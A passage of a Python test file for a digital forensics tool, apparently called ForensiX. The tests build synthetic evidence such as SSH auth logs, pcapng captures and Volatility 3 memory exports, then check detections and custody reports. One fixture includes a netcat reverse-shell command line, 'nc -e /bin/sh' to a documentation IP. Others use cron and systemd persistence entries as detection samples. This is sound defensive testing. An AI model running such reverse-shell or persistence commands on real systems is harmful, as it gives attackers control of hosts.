        out_pinned = self.work_dir / "bsd_pinned"
        buf_pinned = io.StringIO()
        with patch("sys.stdout", buf_pinned):
            rc_pin = main([str(ev_dir), "-o", str(out_pinned), "--log-year", "2026"])
        self.assertEqual(rc_pin, 0)
        self.assertNotIn("Host log notice", buf_pinned.getvalue())
        self.assertIn("2 findings need review (1 high, 1 medium).", buf_pinned.getvalue())

    def test_folder_persistence_cron_and_systemd_trigger_rule4_end_to_end(self):
        from datetime import datetime, timezone
        ev_dir = self.work_dir / "persist_ev"
        (ev_dir / "var" / "log").mkdir(parents=True)
        (ev_dir / "etc" / "systemd" / "system").mkdir(parents=True)
        (ev_dir / "var" / "log" / "auth.log").write_text(
            "2026-10-21T07:12:15+00:00 host sshd[10]: Accepted password for user_1002 from 198.51.100.45 port 41237 ssh2\n"
            "2026-10-21T07:13:00+00:00 host sudo[11]: user_1002 : TTY=pts/0 ; PWD=/home/user_1002 ; USER=root ; COMMAND=/usr/bin/crontab -e\n",
            encoding="utf-8",
        )
        cron_file = ev_dir / "etc" / "crontab"
        cron_file.write_text("* * * * * root /tmp/persist.sh\n", encoding="utf-8")
        svc_file = ev_dir / "etc" / "systemd" / "system" / "evil.service"
        svc_file.write_text(
            "[Unit]\nDescription=Evil Service\n[Service]\nExecStart=/tmp/persist.sh\n[Install]\nWantedBy=multi-user.target\n",
            encoding="utf-8",
        )
        persist_epoch = datetime(2026, 10, 21, 7, 14, 0, tzinfo=timezone.utc).timestamp()
        os.utime(cron_file, (persist_epoch, persist_epoch))
        os.utime(svc_file, (persist_epoch, persist_epoch))

        out_dir = self.work_dir / "persist_out"
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(ev_dir), "-o", str(out_dir), "-v"])
        self.assertEqual(rc, 0)
        out = buf.getvalue()
        self.assertIn("Persistence Modification Following Authentication or Privilege", out)
        self.assertIn("persistence: 2", out)

        rep = json.loads((out_dir / "report_case.json").read_text(encoding="utf-8"))
        matched_names = [d["rule_name"] for d in rep["details"]["detections"] if d.get("matched", True)]
        self.assertIn("Persistence Modification Following Authentication or Privilege", matched_names)
        rule4_matches = [
            d for d in rep["details"]["detections"]
            if d["rule_name"] == "Persistence Modification Following Authentication or Privilege"
        ]
        self.assertGreaterEqual(len(rule4_matches), 2)
        self.assertTrue(all(d["severity"] == "critical" for d in rule4_matches))

    def test_pipeline_generated_custody_ledger_passes_custody_audit(self):
        from forensix.custody_cli import execute_custody_cli

        out_dir = self.work_dir / "custody_audit_out"
        with patch("sys.stdout", io.StringIO()):
            rc = main([str(self.sample_dir), "-o", str(out_dir)])
        self.assertEqual(rc, 0)

        ledger_path = out_dir / "ledger_CASE-2026-SYNTHETIC-001.json"
        self.assertTrue(ledger_path.exists())
        with patch("sys.stdout", io.StringIO()):
            audit_rc, audit_res = execute_custody_cli(["audit", "-l", str(ledger_path)])
        self.assertEqual(audit_rc, 0)
        self.assertIsNotNone(audit_res)
        self.assertEqual(audit_res.audit_status, "VERIFIED")
        self.assertTrue(audit_res.is_valid)

    def test_folder_toplevel_auth_log_parsed_and_auth_logs_not_double_counted(self):
        ev_dir = self.work_dir / "toplevel_auth_ev"
        ev_dir.mkdir(parents=True)
        auth_file = ev_dir / "auth.log"
        auth_file.write_text(
            "2026-10-21T03:14:15+00:00 host sshd[123]: Failed password for invalid user admin from 198.51.100.45 port 41234 ssh2\n"
            "2026-10-21T03:14:18+00:00 host sshd[123]: Failed password for invalid user admin from 198.51.100.45 port 41235 ssh2\n"
            "2026-10-21T03:14:22+00:00 host sshd[123]: Failed password for user_1002 from 198.51.100.45 port 41236 ssh2\n"
            "2026-10-21T03:14:25+00:00 host sshd[123]: Accepted password for user_1002 from 198.51.100.45 port 41237 ssh2\n"
            "2026-10-21T03:15:00+00:00 host sudo[124]: user_1002 : TTY=pts/0 ; PWD=/home/user_1002 ; USER=root ; COMMAND=/bin/bash\n",
            encoding="utf-8",
        )

        out_dir = self.work_dir / "toplevel_auth_out"
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(ev_dir), "-o", str(out_dir), "-v"])
        self.assertEqual(rc, 0)
        out = buf.getvalue()

        rep = json.loads((out_dir / "report_case.json").read_text(encoding="utf-8"))
        # 1 filesystem artifact (auth.log) + 5 auth records (not 11 with duplicate logs)
        self.assertEqual(rep["findings_summary"]["total_host_artifacts"], 6)
        self.assertEqual(len(rep["details"]["detections"]), 2)
        self.assertIn("Total host artifacts: 6", out)
        self.assertIn("By type: auth: 5, filesystem: 1", out)

        host_sec = out.split("3. Host Analysis", 1)[1].split("4. Network Results", 1)[0]
        # Verify auth.log:1 is not duplicated in First entries
        self.assertEqual(host_sec.count("auth.log:1 |"), 1)
        for idx, line in enumerate(out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")

    def test_folder_corrupt_browser_and_broken_symlink_emit_nonfatal_warnings(self):
        ev_dir = self.work_dir / "corrupt_and_symlink_ev"
        (ev_dir / "home" / "alice" / ".mozilla" / "firefox" / "prof.default").mkdir(parents=True)
        (ev_dir / "home" / "alice" / ".config" / "google-chrome" / "Default").mkdir(parents=True)
        (ev_dir / "home" / "alice" / ".mozilla" / "firefox" / "prof.default" / "places.sqlite").write_bytes(
            b"TRUNCATED_SQLITE_BYTES"
        )
        (ev_dir / "home" / "alice" / ".config" / "google-chrome" / "Default" / "History").write_bytes(
            b"CORRUPT_CHROME_HISTORY"
        )
        (ev_dir / "broken_evidence.log").symlink_to("/nonexistent/missing_target.log")

        out_def = self.work_dir / "corrupt_def"
        buf_def = io.StringIO()
        with patch("sys.stdout", buf_def):
            rc_def = main([str(ev_dir), "-o", str(out_def)])
        self.assertEqual(rc_def, 0)
        def_out = buf_def.getvalue()
        self.assertIn("Host log notice", def_out)
        self.assertIn("Skipped filesystem artifact", def_out)
        self.assertIn("Browser history warning", def_out)
        self.assertIn("places.sqlite", def_out)
        self.assertIn("History", def_out)

        out_v = self.work_dir / "corrupt_v"
        buf_v = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc_v = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc_v, 0)
        v_out = buf_v.getvalue()
        self.assertNotIn("...", v_out)
        for idx, line in enumerate(v_out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")
        host_sec = v_out.split("3. Host Analysis", 1)[1].split("4. Network Results", 1)[0]
        net_sec = v_out.split("4. Network Results", 1)[1].split("5. Memory Results", 1)[0]
        self.assertIn("Warning:", host_sec)
        self.assertNotIn("Host log notice", net_sec)

        rep = json.loads((out_v / "report_case.json").read_text(encoding="utf-8"))
        warnings = rep["limitations"]["warnings"]
        self.assertTrue(any("Browser history warning" in w and "places.sqlite" in w for w in warnings), warnings)
        self.assertTrue(any("Browser history warning" in w and "History" in w for w in warnings), warnings)
        self.assertTrue(any("broken_evidence.log" in w for w in warnings), warnings)

    def test_folder_auto_discovers_memory_json_and_routes_single_pcap_and_memory_json(self):
        # 1. Folder containing memory_artifacts.json + unrelated settings.json (no case.json)
        mem_folder = self.work_dir / "mem_folder_no_case"
        mem_folder.mkdir(parents=True)
        src_mem = self.sample_dir / "evidence_memory" / "memory_artifacts.json"
        shutil.copy2(src_mem, mem_folder / "memory_artifacts.json")
        (mem_folder / "settings.json").write_text('{"theme": "dark"}\n', encoding="utf-8")

        out_folder = self.work_dir / "mem_folder_out"
        buf_folder = io.StringIO()
        with patch("sys.stdout", buf_folder):
            rc_folder = main([str(mem_folder), "-o", str(out_folder), "-v"])
        self.assertEqual(rc_folder, 0)
        rep_folder = json.loads((out_folder / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_folder["details"]["memory_artifacts_analyzed"], 6)
        self.assertGreater(len(rep_folder["details"]["detections"]), 0)

        # 2. Direct single PCAP routing through controlled pipeline
        single_pcap = self.work_dir / "single.pcap"
        shutil.copy2(self.sample_dir / "evidence_network" / "traffic_incident.pcap", single_pcap)
        out_pcap = self.work_dir / "single_pcap_out"
        buf_pcap = io.StringIO()
        with patch("sys.stdout", buf_pcap):
            rc_pcap = main([str(single_pcap), "-o", str(out_pcap), "-v"])
        self.assertEqual(rc_pcap, 0)
        pcap_out = buf_pcap.getvalue()
        self.assertIn("Read 6 packets from the network capture.", pcap_out)
        self.assertNotIn("ForensiX Analysis Complete", pcap_out)
        rep_pcap = json.loads((out_pcap / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_pcap["details"]["network_packets_analyzed"], 6)
        self.assertTrue((out_pcap / "ledger_case.json").exists())

        # 3. Direct single ForensiX memory JSON routing through controlled pipeline
        single_mem = self.work_dir / "memory_artifacts.json"
        shutil.copy2(src_mem, single_mem)
        out_mem = self.work_dir / "single_mem_out"
        buf_mem = io.StringIO()
        with patch("sys.stdout", buf_mem):
            rc_mem = main([str(single_mem), "-o", str(out_mem), "-v"])
        self.assertEqual(rc_mem, 0)
        mem_out = buf_mem.getvalue()
        self.assertIn("Found 6 memory items (3 processes, 1 module, 2 sockets).", mem_out)
        self.assertNotIn("ForensiX Analysis Complete", mem_out)
        rep_mem = json.loads((out_mem / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_mem["details"]["memory_artifacts_analyzed"], 6)
        self.assertTrue((out_mem / "ledger_case.json").exists())

        # 4. Generic non-memory JSON and arbitrary binary still use V1 hash mode
        generic_json = self.work_dir / "generic.json"
        generic_json.write_text('{"service": "web", "port": 8080}\n', encoding="utf-8")
        out_v1 = self.work_dir / "v1_generic_out"
        buf_v1 = io.StringIO()
        with patch("sys.stdout", buf_v1):
            rc_v1 = main([str(generic_json), "-o", str(out_v1)])
        self.assertEqual(rc_v1, 0)
        self.assertIn("ForensiX Analysis Complete", buf_v1.getvalue())
        self.assertIn("SHA-256", buf_v1.getvalue())

    def test_folder_and_single_file_support_pcapng_and_volatility3_json(self):
        import ipaddress
        import struct

        def _blk(btype: int, body: bytes, endianness: str = "<") -> bytes:
            pad = (-len(body)) % 4
            padded = body + (b"\x00" * pad)
            tlen = 12 + len(padded)
            return struct.pack(f"{endianness}II", btype, tlen) + padded + struct.pack(f"{endianness}I", tlen)

        def _make_dns_eth_frame(qname: str) -> bytes:
            labels = b"".join(bytes([len(p)]) + p.encode("ascii") for p in qname.split(".")) + b"\x00"
            dns = struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0) + labels + struct.pack(">HH", 1, 1)
            udp = struct.pack(">HHHH", 53535, 53, 8 + len(dns), 0) + dns
            s_ip = ipaddress.IPv4Address("192.0.2.10").packed
            d_ip = ipaddress.IPv4Address("1.1.1.1").packed
            ip_hdr = struct.pack(">BBHHHBBH", 0x45, 0, 20 + len(udp), 1, 0, 64, 17, 0) + s_ip + d_ip
            eth = b"\xaa\xbb\xcc\xdd\xee\x01\x11\x22\x33\x44\x55\x02\x08\x00"
            return eth + ip_hdr + udp

        # Build PCAP-NG capture with an Ethernet DNS packet
        shb = _blk(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1), "<")
        idb = _blk(1, struct.pack("<HHI", 1, 0, 65535), "<")
        dns_frame = _make_dns_eth_frame("c2.example.invalid")
        ts_units = 1713184200 * 1_000_000
        epb = _blk(
            6,
            struct.pack("<IIIII", 0, (ts_units >> 32) & 0xFFFFFFFF, ts_units & 0xFFFFFFFF, len(dns_frame), len(dns_frame))
            + dns_frame,
            "<",
        )

        # Build native Volatility 3 JSON exports
        ev_dir = self.work_dir / "pcapng_vol3_folder"
        ev_dir.mkdir(parents=True)
        pcapng_path = ev_dir / "capture.pcapng"
        pcapng_path.write_bytes(shb + idb + epb)

        vol3_pslist = ev_dir / "vol3_pslist.json"
        vol3_pslist.write_text(
            json.dumps([
                {
                    "PID": 1050,
                    "PPID": 1045,
                    "ImageFileName": "nc",
                    "CommandLine": "nc -e /bin/sh 203.0.113.88 4444",
                    "CreateTime": "2026-10-21T07:17:10Z",
                }
            ]),
            encoding="utf-8",
        )
        vol3_netscan = ev_dir / "vol3_netscan.json"
        vol3_netscan.write_text(
            json.dumps({
                "rows": [
                    {
                        "Proto": "TCPv4",
                        "LocalAddr": "192.0.2.10",
                        "LocalPort": 49152,
                        "ForeignAddr": "203.0.113.88",
                        "ForeignPort": 4444,
                        "State": "ESTABLISHED",
                        "PID": 1050,
                        "Owner": "nc",
                    }
                ]
            }),
            encoding="utf-8",
        )

        # 1. Folder auto-discovery for PCAP-NG + Volatility 3 JSON
        out_folder = self.work_dir / "pcapng_vol3_out"
        buf_folder = io.StringIO()
        with patch("sys.stdout", buf_folder):
            rc_folder = main([str(ev_dir), "-o", str(out_folder), "-v"])
        self.assertEqual(rc_folder, 0)
        folder_out = buf_folder.getvalue()
        self.assertIn("Read 1 packet from the network capture.", folder_out)
        self.assertIn("DNS: 1", folder_out)
        self.assertIn("Found 2 memory items (1 process, 0 modules, 1 socket).", folder_out)
        rep_folder = json.loads((out_folder / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_folder["details"]["network_packets_analyzed"], 1)
        self.assertEqual(rep_folder["details"]["memory_artifacts_analyzed"], 2)
        self.assertGreater(len(rep_folder["details"]["detections"]), 0)

        # 2. Direct single PCAP-NG and direct single Vol3 JSON routing
        out_ng = self.work_dir / "single_ng_out"
        with patch("sys.stdout", io.StringIO()):
            rc_ng = main([str(pcapng_path), "-o", str(out_ng)])
        self.assertEqual(rc_ng, 0)
        rep_ng = json.loads((out_ng / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_ng["details"]["network_packets_analyzed"], 1)

        out_vol = self.work_dir / "single_vol_out"
        with patch("sys.stdout", io.StringIO()):
            rc_vol = main([str(vol3_pslist), "-o", str(out_vol)])
        self.assertEqual(rc_vol, 0)
        rep_vol = json.loads((out_vol / "report_case.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_vol["details"]["memory_artifacts_analyzed"], 1)

    def test_verbose_generated_reports_section_prints_clean_paths(self):
        long_out = (
            self.work_dir
            / "very_long_nested_directory_name_segment_one"
            / "another_deeply_nested_segment_two"
            / "output_folder_three"
        )
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(self.sample_dir), "-o", str(long_out), "-v"])
        self.assertEqual(rc, 0)
        out = buf.getvalue()
        self.assertIn("11. Generated Reports", out)
        self.assertIn("HTML report :", out)
        self.assertIn("JSON report :", out)
        self.assertIn("Custody file:", out)
        self.assertIn("Manifest    :", out)
        self.assertNotIn("forensix dashboard", out)
        self.assertNotIn("Dashboard pivots", out)

    def test_folder_raw_memory_missing_volatility_is_nonfatal_and_audits_custody_inline(self):
        """Verify raw memory images emit a non-fatal Stage 6 notice when Volatility 3 is absent and -v prints inline custody audit."""
        ev_dir = self.work_dir / "mixed_raw_folder"
        (ev_dir / "var" / "log").mkdir(parents=True)
        (ev_dir / "var" / "log" / "auth.log").write_text(
            "2026-10-05T10:00:00Z host sshd[101]: Failed password for invalid user ghost from 198.51.100.9 port 4444 ssh2\n",
            encoding="utf-8",
        )
        raw_dir = ev_dir / "memory" / "deep"
        raw_dir.mkdir(parents=True)
        (raw_dir / "capture.raw").write_bytes(b"SYNTHETIC_RAW_MEMORY_PLACEHOLDER")

        out_v = self.work_dir / "raw_nonfatal_v"
        buf_v = io.StringIO()
        with patch("forensix.memory_cli.VolatilityAdapter") as mock_vol_cls:
            from forensix.volatility_adapter import VolatilityNotFoundError

            mock_vol_cls.return_value.resolve_binary.side_effect = VolatilityNotFoundError("not installed")
            with patch("sys.stdout", buf_v):
                rc_v = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc_v, 0)
        out_text = buf_v.getvalue()
        self.assertIn("Custody Audit: VERIFIED (Overall Valid: YES,", out_text)
        self.assertIn("Custody file:", out_text)
        self.assertNotIn("Dashboard pivots:", out_text)
        self.assertIn("Time range:", out_text)
        self.assertIn("Notice: Raw memory image 'capture.raw' is not supported", out_text)
        self.assertIn("Memory analysis    completed", out_text)

        out_plain = self.work_dir / "raw_nonfatal_plain"
        buf_p = io.StringIO()
        with patch("forensix.memory_cli.VolatilityAdapter") as mock_vol_cls:
            from forensix.volatility_adapter import VolatilityNotFoundError

            mock_vol_cls.return_value.resolve_binary.side_effect = VolatilityNotFoundError("not installed")
            with patch("sys.stdout", buf_p):
                rc_p = main([str(ev_dir), "-o", str(out_plain)])
        self.assertEqual(rc_p, 0)
        self.assertIn("Memory analysis notice", buf_p.getvalue())

    def test_placeholder_only_evidence_folder_shows_guidance_with_rc0(self):
        """Verify an empty or .gitkeep-only folder completes cleanly and points users to sample evidence."""
        ev_dir = self.work_dir / "placeholder_evidence"
        ev_dir.mkdir(parents=True)
        (ev_dir / ".gitkeep").write_bytes(b"")

        out_v = self.work_dir / "placeholder_v"
        buf_v = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc_v = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc_v, 0)
        v_text = buf_v.getvalue()
        self.assertIn("This folder has no forensic evidence files yet (placeholder only).", v_text)
        self.assertIn("Try: forensix examples/case-synthetic -v", v_text)
        self.assertIn("Custody Audit: VERIFIED (Overall Valid: YES,", v_text)

        out_p = self.work_dir / "placeholder_plain"
        buf_p = io.StringIO()
        with patch("sys.stdout", buf_p):
            rc_p = main([str(ev_dir), "-o", str(out_p)])
        self.assertEqual(rc_p, 0)
        p_text = buf_p.getvalue()
        self.assertIn("This folder has no forensic evidence files yet (placeholder only).", p_text)
        self.assertIn("Try: forensix examples/case-synthetic", p_text)

    def test_verbose_stage10_numbering_and_no_section11_duplicate_notices(self):
        """Verify Section 10 keeps consistent 01..12 numbering with warnings and Section 11 avoids duplicate notices."""
        ev_dir = self.work_dir / "stage_warn_folder"
        ev_dir.mkdir(parents=True)
        (ev_dir / "auth.log").write_text(
            "Oct 21 03:14:15 host sshd[123]: Failed password for invalid user admin from 198.51.100.1 port 1234 ssh2\n",
            encoding="utf-8",
        )
        out_v = self.work_dir / "stage_warn_v"
        buf_v = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc, 0)
        text = buf_v.getvalue()

        sec10 = text.split("10. Stage Execution Summary:", 1)[1].split("11. Generated Reports", 1)[0]
        for idx in range(1, 13):
            self.assertIn(f"  {idx:02d}. ", sec10)

        sec11 = text.split("11. Generated Reports", 1)[1]
        self.assertNotIn("Host log notice", sec11)
        self.assertNotIn("Network capture notice", sec11)
        self.assertNotIn("Memory analysis notice", sec11)

    def test_single_raw_memory_and_generic_bin_routing(self):
        """Verify direct .raw/.mem files route to Stage 6 with non-fatal notice while .bin stays in V1 file mode."""
        mem_file = self.work_dir / "capture.mem"
        mem_file.write_bytes(b"RAW_MEM_DUMMY")
        out_mem = self.work_dir / "single_mem_out"
        buf_mem = io.StringIO()
        with patch("forensix.memory_cli.VolatilityAdapter") as mock_vol_cls:
            from forensix.volatility_adapter import VolatilityNotFoundError

            mock_vol_cls.return_value.resolve_binary.side_effect = VolatilityNotFoundError("not installed")
            with patch("sys.stdout", buf_mem):
                rc_mem = main([str(mem_file), "-o", str(out_mem), "-v"])
        self.assertEqual(rc_mem, 0)
        mem_out = buf_mem.getvalue()
        self.assertIn("5. Memory Results", mem_out)
        self.assertIn("Notice: Raw memory image 'capture.mem' is not supported", mem_out)

        bin_file = self.work_dir / "payload.bin"
        bin_file.write_bytes(b"\x00\x01\x02\x03")
        out_bin = self.work_dir / "single_bin_out"
        buf_bin = io.StringIO()
        with patch("sys.stdout", buf_bin):
            rc_bin = main([str(bin_file), "-o", str(out_bin)])
        self.assertEqual(rc_bin, 0)
        bin_out = buf_bin.getvalue()
        self.assertIn("ForensiX Analysis Complete", bin_out)
        self.assertIn("SHA-512     :", bin_out)


if __name__ == "__main__":
    unittest.main()
